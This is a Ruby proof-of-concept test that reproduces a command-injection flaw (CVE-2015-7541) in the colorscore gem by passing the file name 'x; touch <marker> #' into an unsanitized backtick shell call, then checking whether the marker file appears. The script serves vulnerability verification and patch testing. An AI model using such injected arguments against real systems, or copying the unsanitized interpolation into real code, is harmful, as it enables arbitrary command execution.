#!/usr/bin/env ruby
#
# Reproduction for GHSA-73qw-ww62-m54x  (CVE-2015-7541)
# Command injection via unsanitized shell interpolation in Colorscore::Histogram
#
# The vulnerable code in lib/colorscore/histogram.rb line 4:
#
#   output = `convert #{image_path} -resize 400x400 ...`
#
# interpolates image_path directly into a backtick-executed shell command.
# An attacker-controlled image_path can inject arbitrary shell commands.
#
# HOW TO RUN:
#   ruby test/command_injection_repro.rb
#
# EXPECTED OUTPUT (vulnerable):
#   A marker file /tmp/colorscore_pwned is created, proving arbitrary command
#   execution. The script prints VULNERABLE and exits with code 1.
#
# EXPECTED OUTPUT (patched):
#   No marker file is created. The script prints NOT VULNERABLE and exits 0.

$LOAD_PATH.unshift File.expand_path("../lib", __dir__)
require "colorscore"

MARKER = "/tmp/colorscore_pwned_#{$$}"

# Clean up any leftover marker
File.delete(MARKER) if File.exist?(MARKER)

# Craft a malicious image_path that injects a command.
# The payload: after a semicolon, touch creates a marker file,
# then '#' comments out the rest of the convert command line.
malicious_path = "x; touch #{MARKER} #"

puts "=== GHSA-73qw-ww62-m54x Reproduction ==="
puts "Vulnerable file: lib/colorscore/histogram.rb:4"
puts "Payload:         Colorscore::Histogram.new(#{malicious_path.inspect})"
puts

begin
  # This triggers the backtick execution with unsanitized input
  Colorscore::Histogram.new(malicious_path)
rescue => e
  # Errors from convert are expected; what matters is whether the
  # injected command ran before/alongside the error.
  puts "  (convert error is expected: #{e.class})"
end

puts

if File.exist?(MARKER)
  File.delete(MARKER)
  puts "RESULT: VULNERABLE"
  puts "  The injected command executed and created the marker file."
  puts "  Arbitrary shell commands can be run via image_path parameter."
  exit 1
else
  puts "RESULT: NOT VULNERABLE"
  puts "  The injected command did NOT execute. Input is properly sanitized."
  exit 0
end
